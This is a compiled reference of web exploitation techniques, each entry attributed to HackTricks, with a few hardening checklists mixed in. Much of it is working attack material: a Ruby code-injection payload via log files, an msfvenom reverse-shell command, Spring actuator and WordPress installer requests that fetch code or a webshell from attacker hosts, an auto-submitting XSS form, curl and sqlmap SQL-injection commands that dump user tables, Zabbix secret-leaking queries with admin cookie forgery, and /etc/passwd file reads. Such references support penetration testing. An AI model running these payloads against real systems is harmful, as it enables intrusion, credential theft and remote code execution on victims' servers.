3. After authentication, the gem follows the attacker-controlled cross-origin redirect. If authentication information is incorporated into that flow, it may be exposed and lead to account compromise.

During testing, inspect `Gemfile.lock` for `google_sign_in` before 1.3.0 and determine how the application stores session/flash data. Confirm the chained behavior through the `Location` header; do not assume a directly supplied query parameter alone reaches the persisted redirect.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## End-to-end exploitation

**Target:** N/A (reference: HACKTRICKS)

1. Send the following as the backup script name (URL-encode the first newline as `%0A` if needed):
   ```
   \n][0]=1;system("id > /tmp/pwned")#://../../../../logs/error.log
   ```
2. The app logs your raw string into `logs/error.log`.
3. The app computes `cleanpath` which resolves to `../logs/error.log` and calls `load` on it.
4. Ruby executes the code you injected in the log.

To exfiltrate a file in a CTF-like environment:
```
\n][0]=1;f=Dir['/tmp/flag*.txt'][0];c=File.read(f);puts c#://../../../../logs/error.log
```
URL-encoded PoC (first char is a newline):
```
%0A%5D%5B0%5D%3D1%3Bf%3DDir%5B%27%2Ftmp%2Fflag%2A.txt%27%5D%5B0%5D%3Bc%3DFile.read(f)%3Bputs%20c%23%3A%2F%2F..%2F..%2F..%2F..%2Flogs%2Ferror.log
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Complete chain

**Target:** N/A (reference: HACKTRICKS)

1) Pre‑auth attacker poisons HtmlCache with arbitrary HTML by reflectively invoking WebControl.AddToCache via XAML AjaxScriptManager.
2) Poisoned HTML serves JavaScript that nudges an authenticated Content Editor user through the FixHtml flow.
3) The FixHtml page triggers convertToRuntimeHtml → ConvertWebControls, which deserializes attacker‑controlled base64 via BinaryFormatter → RCE under the Sitecore app pool identity.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Abusing the bypass

**Target:** N/A (reference: HACKTRICKS)

1. Identify a header that is filtered or validated server-side (for example, by reading source code, documentation, or error messages).
2. Send the **same header with different casing**. Whether the spelling survives to vulnerable user code depends on the server and framework, so test the complete proxy-to-application chain.
3. If the downstream component treats headers in a case-insensitive way (most do), it will accept the attacker-controlled value.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Request-body `Content-Encoding` abuse

**Target:** N/A (reference: HACKTRICKS)

1. Send a **POST** with a **non-empty body** and vary `Content-Encoding` across `gzip`, `deflate`, `br`, `compress`, and `identity`.
2. Compare behavior when the same endpoint receives the same body **without** `Content-Encoding`.
3. Look for crashes, connection resets, allocator aborts, `500` responses, or inconsistent `4xx/5xx` handling.
4. Repeat through the **real origin** and through any **reverse proxy/WAF**, because proxies may strip the header, synthesize their own `415`, or hide the backend `Server` header.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Exploitation Techniques:**

**Target:** N/A (reference: HACKTRICKS)

1. **Remote Code Execution via '/jolokia'**:
   - The `/jolokia` actuator endpoint exposes the Jolokia Library, which allows HTTP access to MBeans.
   - The `reloadByURL` action can be exploited to reload logging configurations from an external URL, which can lead to blind XXE or Remote Code Execution via crafted XML configurations.
   - Example exploit URL: `http://localhost:8090/jolokia/exec/ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator/reloadByURL/http:!/!/artsploit.com!/logback.xml`.
2. **Config Modification via '/env'**:

   - If Spring Cloud Libraries are present, the `/env` endpoint allows modification of environmental properties.
   - Properties can be manipulated to exploit vulnerabilities, such as the XStream deserialization vulnerability in the Eureka serviceURL.
   - Example exploit POST request:

     ```
     POST /env HTTP/1.1
     Host: 127.0.0.1:8090
     Content-Type: application/x-www-form-urlencoded
     Content-Length: 65

     eureka.client.serviceUrl.defaultZone=http://artsploit.com/n/xstream
     ```

3. **Other Useful Settings**:
   - Properties like `spring.datasource.tomcat.validationQuery`, `spring.datasource.tomcat.url`, and `spring.datasource.tomcat.max-active` can be manipulated for various exploits, such as SQL injection or altering database connection strings.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Related Topics:**

**Target:** N/A (reference: HACKTRICKS)

1.  **Env + H2 RCE**:
    - Details on exploiting the combination of `/env` endpoint and H2 database can be found [here](https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database).

2.  **SSRF on Spring Boot Through Incorrect Pathname Interpretation**:
   - The Spring framework's handling of matrix parameters (`;`) in HTTP pathnames can be exploited for Server-Side Request Forgery (SSRF).
   - Example exploit request:

```http
GET ;@evil.com/url HTTP/1.1
Host: target.com
Connection: close
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Defensive notes

**Target:** N/A (reference: HACKTRICKS)

1. **Never deploy debug** (`APP_ENV=dev`, `APP_DEBUG=1`) to production; block `/app_dev.php`, `/_profiler`, `/_wdt` in the web-server config.
2. Store secrets in env vars or `vault/secrets.local.php`, *never* in files accessible through the document-root.
3. Enforce patch management – subscribe to Symfony security advisories and keep at least the LTS patch-level (5.4.x until Nov 2025, 6.4 until Nov 2027, 7.4 until Nov 2029).
4. If you run on Windows, upgrade immediately to mitigate CVE-2024-51736 & CVE-2026-24739 or add a `open_basedir`/`disable_functions` defence-in-depth.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Cheat‑sheet

**Target:** N/A (reference: HACKTRICKS)

1. Presence check:
2. GET /Telerik.Web.UI.WebResource.axd
3. Look for handler mapping in web.config
4. Exploit skeleton:
5. Universal DoS:
6. Trigger resolver:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## From DoS to RCE – escalation patterns

**Target:** N/A (reference: HACKTRICKS)

Unsafe constructor execution unlocks many target‑specific gadgets and chains. Hunt for:

1) Parameterless constructors that process attacker input
- Some ctors (or static initializers) immediately read Request query/body/cookies/headers and (de)serialize them.
- Example (Sitecore): a ctor chain reaches GetLayoutDefinition() which reads HTTP body "layout" and deserializes JSON via JSON.NET.

2) Constructors that touch files
- Constructors that load or deserialize configuration or blobs from disk can be coerced if you can write to those paths (uploads, temporary, or data directories).

3) Constructors performing app-specific ops
- Resetting state, toggling modules, or terminating processes.

4) Constructors/static ctors that register AppDomain event handlers
- Many apps add AppDomain.CurrentDomain.AssemblyResolve handlers that build DLL paths from args.Name without sanitization. If you can influence type resolution you can coerce arbitrary DLL loads from attacker‑controlled paths.

5) Forcing AssemblyResolve via Type.GetType
- Request a non-existent type to force CLR resolution and invoke registered (possibly insecure) resolvers. Example assembly-qualified name:

```
This.Class.Does.Not.Exist, watchTowr
```

6) Finalizers with destructive side effects
- Some types delete fixed-path files in finalizers. Combined with link-following or predictable paths this can enable local privilege escalation in certain environments.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## MSFVenom Reverse Shell

**Target:** N/A (reference: HACKTRICKS)

1. Create the war to deploy:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST_IP> LPORT=<LPORT> -f war -o revshell.war
```

2. Upload `revshell.war` and request its deployed context (`/revshell/`).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Attack surface

**Target:** N/A (reference: HACKTRICKS)

1. Locate the web console on TCP/80 or TCP/443 and record its displayed build.
2. Test TCP/9999 from management and tenant networks, not only from the Internet.
3. Where Cloud Connect is deployed, test TCP/6180 because the gateway may relay the agent protocol unchanged.
4. Capture both the outer `ConnectionHub` handshake and the tunneled TLS exchange; authentication does not happen at the first protocol parser.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Authenticated arbitrary file write

**Target:** N/A (reference: HACKTRICKS)

The agent-facing `SaveFiles` RPC combined a fixed share with an attacker-controlled subfolder and later combined that result with an attacker-controlled filename. The relevant pattern was:

```csharp
var target = Path.Combine(shareRoot, package.DefinedPathSubfolder);
var file = Path.Combine(target, item.FileName);
Directory.CreateDirectory(target);
new FileStream(file, FileMode.Create, FileAccess.ReadWrite);
```

A rooted Windows value such as `C:\inetpub\wwwroot` in the second `Path.Combine` argument discards the intended share root. This produces an arbitrary file-write primitive without `..\` sequences, so traversal-only signatures miss it. `Directory.CreateDirectory` creates a missing destination, and `FileMode.Create` creates or truncates the chosen file with the VSPC service account's privileges.

See [Archive Extraction Path Traversal](../../generic-hacking/archive-extraction-path-traversal.md) for the same rooted-path override and containment-check pattern in .NET. If the destination is an active IIS web root, writing an executable server-side page and requesting it yields execution as the application-pool identity; continue with the [IIS writable-webroot methodology](iis-internet-information-services.md).

The VSPC chain was therefore:

1. Reach TCP/9999 or the TCP/6180 relay.
2. Obtain the subject identifiers of a connected agent.
3. Present a self-signed certificate containing those identifiers.
4. Abuse the unbound global login lookup to obtain unrestricted RPC invocation.
5. Request a genuine agent PKCS#12 credential.
6. Reconnect with that credential and call `SaveFiles` with a rooted destination.
7. Write into an executable or configuration sink such as the IIS web root.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Hardening Checklist

**Target:** N/A (reference: HACKTRICKS)

1. **Sanitise** every string before it hits `v-html` (DOMPurify).
2. **Whitelist** allowed schemes, attributes, components, and events; never spread attacker-controlled property names into SSR elements.
3. **Avoid `eval`** and dynamic templates altogether.
4. **Patch dependencies weekly** and monitor advisories.
5. **Send strong HTTP headers** (CSP, HSTS, XFO, CSRF).
6. **Lock your supply chain** with audits, lockfiles, and signed commits.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Apache CXF MTOM/XOP `xop:Include` as file-read / SSRF primitive

**Target:** N/A (reference: HACKTRICKS)

If a SOAP service uses **Apache CXF** with **MTOM/XOP** enabled, test whether a parameter accepts an inline `xop:Include` element inside a **`multipart/related`** request whose root part is **`application/xop+xml`**. Apache's advisory for **CVE-2022-46364** states vulnerable versions parse the `href` of `XOP:Include` in MTOM requests and can perform SSRF-style fetches.

Why this matters in practice:

- Many testers try only plain `text/xml` SOAP bodies and miss that the vulnerable code path is reached only after switching to **MIME multipart + XOP**.
- If the application **reflects** the affected parameter in the SOAP response, the SSRF primitive can become **arbitrary local file read** by using `file://`.
- Even without reflection, `http://`/`https://` targets can still be useful for **blind SSRF** against internal services.

Minimal structure to adapt to the target operation:

```http
POST /service HTTP/1.1
Content-Type: multipart/related; type="application/xop+xml"; start="<root.message@cxf.apache.org>"; boundary="MIME_boundary"

--MIME_boundary
Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
Content-ID: <root.message@cxf.apache.org>

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:xop="http://www.w3.org/2004/08/xop/include">
  <soap:Body>
    <ns:OPERATION xmlns:ns="http://target/">
      <ns:PARAM><xop:Include href="file:///etc/passwd"/></ns:PARAM>
    </ns:OPERATION>
  </soap:Body>
</soap:Envelope>
--MIME_boundary--
```

Practical triage:

1. Identify CXF version from the JAR, error pages, banners, or decompiled service artifacts.
2. Generate a valid SOAP request first (`?wsdl`, SoapUI, Burp WSDLer, traced client, decompiled stubs).
3. Convert the request to **`multipart/related`** and replace a parameter value with `xop:Include`.
4. Test `file:///etc/passwd` for reflection-based reads and `http://<collaborator>` for SSRF.

After obtaining local file read, high-value targets often include:

- **systemd units** in `/etc/systemd/system/` and `/lib/systemd/system/` for `ExecStart=`, `EnvironmentFile=`, usernames, bind addresses, and credentials passed on the command line
- **`/proc/<pid>/cmdline`** to recover full launch arguments of interesting services
- **`/proc/<pid>/environ`** to recover secrets injected as environment variables
- service-specific config, env, or wrapper scripts referenced by the unit file
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Authorization & Business Logic (AuthN != AuthZ) — tRPC/Zod protectedProcedure pitfalls

**Target:** N/A (reference: HACKTRICKS)

Modern TypeScript stacks commonly use tRPC with Zod for input validation. In tRPC, `protectedProcedure` typically ensures the request has a valid session (authentication) but does not imply the caller has the right role/permissions (authorization). This mismatch leads to Broken Function Level Authorization/BOLA if sensitive procedures are only gated by `protectedProcedure`.

- Threat model: Any low-privileged authenticated user can call admin-grade procedures if role checks are missing (e.g., background migrations, feature flags, tenant-wide maintenance, job control).
- Black-box signal: `POST /api/trpc/<router>.<procedure>` endpoints that succeed for basic accounts when they should be admin-only. Self-serve signups drastically increase exploitability.
- Typical tRPC route shape (v10+): JSON body wrapped under `{"input": {...}}`.

Example vulnerable pattern (no role/permission gate):

```ts
// The endpoint for retrying a migration job
// This checks for a valid session (authentication)
retry: protectedProcedure
  // but not for an admin role (authorization).
  .input(z.object({ name: z.string() }))
  .mutation(async ({ input, ctx }) => {
    // Logic to restart a sensitive migration
  }),
```

Practical exploitation (black-box)

1) Register a normal account and obtain an authenticated session (cookies/headers).
2) Enumerate background jobs or other sensitive resources via “list”/“all”/“status” procedures.

```bash
curl -s -X POST 'https://<tenant>/api/trpc/backgroundMigrations.all' \
  -H 'Content-Type: application/json' \
  -b '<AUTH_COOKIES>' \
  --data '{"input":{}}'
```

3) Invoke privileged actions such as restarting a job:

```bash
curl -s -X POST 'https://<tenant>/api/trpc/backgroundMigrations.retry' \
  -H 'Content-Type: application/json' \
  -b '<AUTH_COOKIES>' \
  --data '{"input":{"name":"<migration_name>"}}'
```

Impact to assess

- Data corruption via non-idempotent restarts: Forcing concurrent runs of migrations/workers can create race conditions and inconsistent partial states (silent data loss, broken analytics).
- DoS via worker/DB starvation: Repeatedly triggering heavy jobs can exhaust worker pools and database connections, causing tenant-wide outages.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Core login parser differential → DOM clobbering → RCE (XSS2Shell)

**Target:** N/A (reference: HACKTRICKS)

WordPress core before the August 2026 security backports (fixed in 7.0.3) contained a pre-authentication login-screen XSS that could be chained to PHP execution when a logged-in single-site administrator visited an attacker-controlled page. The interesting part is the composition of individually limited primitives rather than the CVE itself.

The root cause was a **parser differential**. An invalid username passed through `sanitize_user()`/`wp_strip_all_tags()`; PHP `strip_tags()` treated `< area ...>` (whitespace after `<`) as text, but the later `wp_kses_post()` pass interpreted it as an allowed `<area>` element. This turned a value expected to be plain text into attacker-controlled DOM on `wp-login.php`.

The browser-side chain illustrates useful audit targets and combines [DOM clobbering](../../pentesting-web/xss-cross-site-scripting/dom-clobbering.md) with [SOME](../../pentesting-web/xss-cross-site-scripting/some-same-origin-method-execution.md):

1. Inject elements whose IDs/classes match selectors used by the globally enqueued `user-profile.js`. Its automatic password-generator click reaches a color-scheme handler; two absent inputs both evaluate to `undefined`, so its equality guard succeeds.
2. Clobber the otherwise undefined global `ajaxurl` with `<area id=ajaxurl href=...>`. When jQuery coerces the element to a string, its `href` becomes the AJAX destination.
3. Point that request to the same-origin REST index with `_method=GET` and `_jsonp=<callback>`. The JavaScript response is evaluated by jQuery; `_envelope=1` can keep the outer response status at 200 when the inner REST response is an error.
4. For the demonstrated RCE chain, a child window executes a restricted callback such as `window.opener.approve.click` against the Application Password approval form in its same-origin opener. The approved credential is delivered to the attacker's `success_url`.
5. Use the administrator Application Password for authenticated REST calls, publish JavaScript using `unfiltered_html`, navigate the administrator to it, then use the administrator cookie context to obtain the plugin-upload nonce and upload a ZIP containing a directly reachable PHP file. This last stage still depends on the victim having the relevant single-site administrator capabilities.

A minimal authorized-test form for the pre-auth XSS primitive is shown below. The whitespace immediately after each `<` is significant.

```html
<form id="poc" method="post" action="https://target.example/wp-login.php">
  <input type="hidden" name="log" value='< area id=ajaxurl href="/?rest_route=/&amp;_method=GET&amp;_jsonp=alert&amp;_envelope=1">< div id=color-picker class=reset-pass-submit>< button class="wp-generate-pw color-option">X'>
  <input type="hidden" name="pwd" value="x">
</form>
<script>document.getElementById('poc').submit()</script>
```

Useful hunting indicators derived from the chain are suspicious `log` values containing `<` plus whitespace before `area`, `div`, or `button`; REST requests combining `_jsonp`, `_method`, and `_envelope`; unexpected visits to `authorize-application.php`; new Application Passwords; REST page creation followed by plugin ZIP upload; and direct requests to a newly created plugin PHP file.

WordPress 7.0.3 escaped the failed-login value and announced backports for branches still eligible for security maintenance. Version strings alone are therefore insufficient: verify that the applicable security build/backport is installed.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exploitation flow

**Target:** N/A (reference: HACKTRICKS)

1. Register/compromise a low-privileged account (Subscriber is enough) and grab the `mvl_theme_install_base` nonce from the Motors dashboard UI.
2. Build a plugin ZIP whose top-level directory matches the expected slug `motors-car-dealership-classified-listings/` and embed a backdoor or webshell in the `*.php` entry points.
3. Host the ZIP and trigger the installer by pointing the handler to your URL:

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: victim.tld
Cookie: wordpress_logged_in_=...
Content-Type: application/x-www-form-urlencoded

action=mvl_theme_install_base&nonce=<leaked_nonce>&plugin=https%3A%2F%2Fattacker.tld%2Fmotors-car-dealership-classified-listings.zip
```

Because the handler reads `$_GET['plugin']`, the same payload can also be sent via the query string.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Uploading and activating malicious plugin

**Target:** N/A (reference: HACKTRICKS)

This method involves the installation of a malicious plugin known to be vulnerable and can be exploited to obtain a web shell. This process is carried out through the WordPress dashboard as follows:

1. **Plugin Acquisition**: The plugin is obtained from a source like Exploit DB like [**here**](https://www.exploit-db.com/exploits/36374).
2. **Plugin Installation**:
   - Navigate to the WordPress dashboard, then go to `Dashboard > Plugins > Upload Plugin`.
   - Upload the zip file of the downloaded plugin.
3. **Plugin Activation**: Once the plugin is successfully installed, it must be activated through the dashboard.
4. **Exploitation**:
   - With the plugin "reflex-gallery" installed and activated, it can be exploited as it is known to be vulnerable.
   - The Metasploit framework provides an exploit for this vulnerability. By loading the appropriate module and executing specific commands, a meterpreter session can be established, granting unauthorized access to the site.
   - It's noted that this is just one of the many methods to exploit a WordPress site.

The content includes visual aids depicting the steps in the WordPress dashboard for installing and activating the plugin. However, it's important to note that exploiting vulnerabilities in this manner is illegal and unethical without proper authorization. This information should be used responsibly and only in a legal context, such as penetration testing with explicit permission.

**For more detailed steps check:** [**https://www.hackingarticles.in/wordpress-reverse-shell/**](https://www.hackingarticles.in/wordpress-reverse-shell/)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Unauthenticated SQL Injection via insufficient validation (WP Job Portal <= 2.3.2)

**Target:** N/A (reference: HACKTRICKS)

The WP Job Portal recruitment plugin exposed a **savecategory** task that ultimately executes the following vulnerable code inside `modules/category/model.php::validateFormData()`:

```php
$category  = WPJOBPORTALrequest::getVar('parentid');
$inquery   = ' ';
if ($category) {
    $inquery .= " WHERE parentid = $category ";   // <-- direct concat ✗
}
$query  = "SELECT max(ordering)+1 AS maxordering FROM "
        . wpjobportal::$_db->prefix . "wj_portal_categories " . $inquery; // executed later
```

Issues introduced by this snippet:

1. **Unsanitised user input** – `parentid` comes straight from the HTTP request.
2. **String concatenation inside the WHERE clause** – no `is_numeric()` / `esc_sql()` / prepared statement.
3. **Unauthenticated reachability** – although the action is executed through `admin-post.php`, the only check in place is a **CSRF nonce** (`wp_verify_nonce()`), which any visitor can retrieve from a public page embedding the shortcode `[wpjobportal_my_resumes]`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Unauthenticated SQL Injection via insufficient validation (WP Job Portal <= 2.3.2) — Exploitation

**Target:** N/A (reference: HACKTRICKS)

1. Grab a fresh nonce:
   ```bash
   curl -s https://victim.com/my-resumes/ | grep -oE 'name="_wpnonce" value="[a-f0-9]+' | cut -d'"' -f4
   ```
2. Inject arbitrary SQL by abusing `parentid`:
   ```bash
   curl -X POST https://victim.com/wp-admin/admin-post.php \
        -d 'task=savecategory' \
        -d '_wpnonce=<nonce>' \
        -d 'parentid=0 OR 1=1-- -' \
        -d 'cat_title=pwn' -d 'id='
   ```
   Confirm the injection using the response behavior documented for the affected version (for example, a controlled boolean or time-based difference); this particular query path does not inherently print arbitrary selected columns.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Privilege escalation via stale role restoration and missing authorization (ASE "View Admin as Role")

**Target:** N/A (reference: HACKTRICKS)

1. Trusts `$_REQUEST['reset-for']` and a plugin option without server-side authorization.
2. If a user previously had higher privileges saved in `_asenha_view_admin_as_original_roles` and was downgraded, they can restore them by hitting the reset path.
3. In some deployments, any authenticated user could trigger a reset for another username still present in `viewing_admin_as_role_are` (broken authorization).
4. Look for role-switching features that persist “original roles” in user meta (e.g., `_asenha_view_admin_as_original_roles`).
5. Identify reset/restore paths that:
6. Read usernames from `$_REQUEST` / `$_GET` / `$_POST`.
7. Modify roles via `add_role()` / `remove_role()` without `current_user_can()` and `wp_verify_nonce()` / `check_admin_referer()`.
8. Authorize based on a plugin option array (e.g., `viewing_admin_as_role_are`) instead of the actor’s capabilities.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Unauthenticated Arbitrary File Deletion via wp_ajax_nopriv (Litho Theme <= 3.0)

**Target:** N/A (reference: HACKTRICKS)

WordPress themes and plugins frequently expose AJAX handlers through the `wp_ajax_` and `wp_ajax_nopriv_` hooks.  When the **_nopriv_** variant is used **the callback becomes reachable by unauthenticated visitors**, so any sensitive action must additionally implement:

1. A **capability check** (e.g. `current_user_can()` or at least `is_user_logged_in()`), and
2. A **CSRF nonce** validated with `check_ajax_referer()` / `wp_verify_nonce()`, and
3. **Strict input sanitisation / validation**.

The Litho multipurpose theme (< 3.1) forgot those 3 controls in the *Remove Font Family* feature and ended up shipping the following code (simplified):

```php
function litho_remove_font_family_action_data() {
    if ( empty( $_POST['fontfamily'] ) ) {
        return;
    }
    $fontfamily = str_replace( ' ', '-', $_POST['fontfamily'] );
    $upload_dir = wp_upload_dir();
    $srcdir  = untrailingslashit( wp_normalize_path( $upload_dir['basedir'] ) ) . '/litho-fonts/' . $fontfamily;
    $filesystem = Litho_filesystem::init_filesystem();

if ( file_exists( $srcdir ) ) {
        $filesystem->delete( $srcdir, FS_CHMOD_DIR );
    }
    die();
}
add_action( 'wp_ajax_litho_remove_font_family_action_data',        'litho_remove_font_family_action_data' );
add_action( 'wp_ajax_nopriv_litho_remove_font_family_action_data', 'litho_remove_font_family_action_data' );
```

Issues introduced by this snippet:

* **Unauthenticated access** – the `wp_ajax_nopriv_` hook is registered.
* **No nonce / capability check** – any visitor can hit the endpoint.
* **No path sanitisation** – the user–controlled `fontfamily` string is concatenated to a filesystem path without filtering, allowing classic `../../` traversal.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exploitation flow

**Target:** N/A (reference: HACKTRICKS)

1) Trigger audit insert with SQLi in clientip

- Connect to TCP/10051 and send a Zabbix framed message with request="command" including sid, hostid, scriptid, and clientip set to a SQL expression that will be concatenated by the server and evaluated.

Minimal message (JSON body) fields:

```json
{
  "request": "command",
  "sid": "<low-priv-sessionid>",
  "scriptid": "1",
  "clientip": "' + (SQL_PAYLOAD) + '",
  "hostid": "10084"
}
```

For these versions, the full wire format is `ZBXD\x01` followed by an 8-byte little-endian payload length and the UTF-8 JSON body. You can use pwntools or a socket client to construct it.

2) Time-bruteforce secrets via conditional sleep

Use conditional expressions to leak hex-encoded secrets one character at a time by measuring response time. The following expressions target the MySQL-compatible schema used in the referenced lab and PoC; adjust functions and schema names for the target database and version:

- Leak global session_key from config:

```sql
(select CASE WHEN (ascii(substr((select session_key from config),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
```

- Leak a candidate administrative session ID from `sessions` (the `userid=1` assumption is lab-specific):

```sql
(select CASE WHEN (ascii(substr((select sessionid from sessions where userid=1 limit 1),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
```

Notes:

- charset: 32 hex chars [0-9a-f]
- Pick `T_TRUE` much greater than `T_FALSE` (for example, 10 versus 1) and measure wall-clock time per attempt
- Ensure your scriptid is actually authorized for the user; otherwise no audit row is produced and timing won’t work

3) Forge Admin cookie

For the cookie format described above, once you have:

- session_key: 32-hex from config.session_key
- `admin_sessionid`: a current 32-hex session identifier for the intended administrative account

Compute:

- sign = HMAC_SHA256(key=session_key, data=json.dumps({sessionid, serverCheckResult:true, serverCheckTime:now}, sort by key, compact))
- zbx_session = Base64(JSON_with_sign)

Set the cookie zbx_session to this value and GET /zabbix.php?action=dashboard.view to validate Admin access.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Blind SQLi in `action=removetag`

**Target:** N/A (reference: HACKTRICKS)

In vulnerable ZoneMinder **`1.37.* <= 1.37.64`**, the **`tid`** parameter in:

```text
/zm/index.php?view=request&request=event&action=removetag&tid=1
```

can reach code that safely uses **`$_REQUEST['tid']`** in one query and then later concatenates it into:

```php
$sql = "SELECT * FROM Events_Tags WHERE TagId = $tagId";
```

Useful workflow:

1. Prove injection with a **time-based** payload such as **`SLEEP(5)`**.
2. Check if a **faster Boolean oracle** exists by appending conditions that preserve or break the response.
3. Determine the **UNION column count**.
4. Feed the working shape to **sqlmap** instead of waiting for slow time-based extraction.

Example from a real exploitation chain where the original query accepted **4 columns** and HTTP **`200`** indicated **True**:

```bash
sqlmap -r removetag.request -p tid --batch \
  --prefix="1 UNION SELECT 1,2,3,4 WHERE " \
  --code 200 --technique=B --flush-session
```

Then enumerate only what matters:

```bash
sqlmap -r removetag.request -p tid --batch \
  --prefix="1 UNION SELECT 1,2,3,4 WHERE " \
  --code 200 --technique=B \
  -D zm -T Users -C Username,Password,Name,Email --dump
```

This is especially useful when the application provides a better **Boolean** signal than sqlmap initially discovers by itself.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Signed requests + client-side-only validation

**Target:** N/A (reference: HACKTRICKS)

motionEye signs config requests with **`_signature`**, so directly editing a captured JSON body normally breaks the request. However, some dangerous fields are only protected by **client-side JavaScript validation**.

A practical approach is:

1. Use the legitimate UI so the browser generates a valid **`_signature`**.
2. In DevTools, neutralise the validator, for example:

```javascript
configUiValid = function() { return true; };
```

3. Submit the malicious value through the normal UI workflow.

This is useful when the UI blocks characters such as **`$`**, but the backend still accepts them.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bypassing Security Controls with `X-Forwarded-For`

**Target:** N/A (reference: HACKTRICKS)

An attacker can nominate `X-Forwarded-For` as hop-by-hop to make a compliant intermediary remove it. The exploit is not that the proxy forwards a spoofed value; it is that a downstream component may fail open when the trusted provenance field is unexpectedly absent.

**Attack Scenario:**

1. The attacker sends an HTTP request to a web application behind a proxy, including a fake IP address in the `X-Forwarded-For` header.
2. The attacker also includes the `Connection: close, X-Forwarded-For` header, prompting the proxy to treat `X-Forwarded-For` as hop-by-hop.
3. The misconfigured proxy forwards the request to the web application without the spoofed `X-Forwarded-For` header.
4. The web application, not seeing the original `X-Forwarded-For` header, might consider the request as coming directly from a trusted proxy, potentially allowing unauthorized access.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Cache Poisoning via Hop-by-Hop Header Injection

**Target:** N/A (reference: HACKTRICKS)

If a nominated field changes an origin response but is omitted from the cache key, a cache may store the attacker-influenced response and serve it to other users. Whether `Cookie` can be nominated, removed, and cached this way depends on the exact intermediary chain and cache policy; confirm each hop instead of assuming the scenario works generically.

**Attack Scenario:**

1. An attacker sends a request to a web application with a hop-by-hop header that should not be cached (e.g., `Connection: close, Cookie`).
2. The poorly configured cache server does not remove the hop-by-hop header and caches the response specific to the attacker's session.
3. Future users requesting the same resource receive the cached response, which was tailored for the attacker, potentially leading to session hijacking or exposure of sensitive information.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Cookie Tampering

**Target:** N/A (reference: HACKTRICKS)

1. **Examine Cookies**: Many websites store crucial information in cookies. Inspect these cookies for any data related to payment status or user authentication.
2. **Modify Cookie Values**: Alter the values stored in the cookies and observe how the website's response or behavior changes.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Parameter Manipulation

**Target:** N/A (reference: HACKTRICKS)

1. **Change parameter values**: Alter values such as _Success_, _Referrer_, or _Callback_, and also test amount, currency, quantity, product/order ID, discount, and shipping fields. A client-side `false` to `true` change must never mark an order paid.
2. **Remove Parameters**: Try removing certain parameters altogether to see how the system reacts. Some systems might have fallbacks or default behaviors when expected parameters are missing.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Response Tampering

**Target:** N/A (reference: HACKTRICKS)

1. **Intercept Responses**: Use tools to intercept and analyze the responses from the server. Look for any data that might indicate a successful transaction or reveal the next steps in the payment process.
2. **Modify responses**: Change the browser-visible response to simulate success. This should affect only presentation; fulfillment must wait for a verified server-to-server result. Also replay, reorder, duplicate, and omit callbacks/webhooks to test idempotency and state transitions.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## URL Analysis

**Target:** N/A (reference: HACKTRICKS)

If you encounter a parameter that contains a URL, especially one following the pattern _example.com/payment/MD5HASH_, it requires closer examination. Here's a step-by-step approach:

1. **Copy the URL**: Extract the URL from the parameter value.
2. **Independent inspection**: Open the copied URL in a separate browser profile and determine whether possession of the URL alone authorizes access, whether it expires, and whether it is bound to the correct user and order.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Authenticated HTML cache entries targeted with query cache busters

**Target:** N/A (reference: HACKTRICKS)

Not every WCD requires path confusion or static extensions. A very common variant is: **authenticated HTML response + shared cacheability + attacker-controlled cache key + user-specific secret in the body**.

Typical indicators:

- The authenticated page returns **`X-Cache: MISS`** on first load and **`X-Cache: HIT`** when replayed.
- **`Cache-Control`** allows shared caching (for example, it lacks **`private`** / **`no-store`**).
- The HTML source contains **victim-specific data** such as JWTs, CSRF tokens, email addresses, account settings, or bootstrapped session objects inside inline JavaScript.

Minimal validation flow:

1. Authenticate and request a page that should be user-specific (homepages are still interesting if they bootstrap session state).
2. Replay the exact request in Burp Repeater.
3. Compare **`X-Cache`**, **`Age`**, and **`Cache-Control`**.
4. Inspect the cached body, not just the headers: if secrets are embedded in the HTML/JS, another user hitting the same cache key may receive them.

If many users constantly overwrite the shared entry, add an **attacker-chosen query parameter** to isolate the cache key:

```http
GET /?cacheBuster=1 HTTP/1.1
Host: target.com
Cookie: session=<victim-session>
```

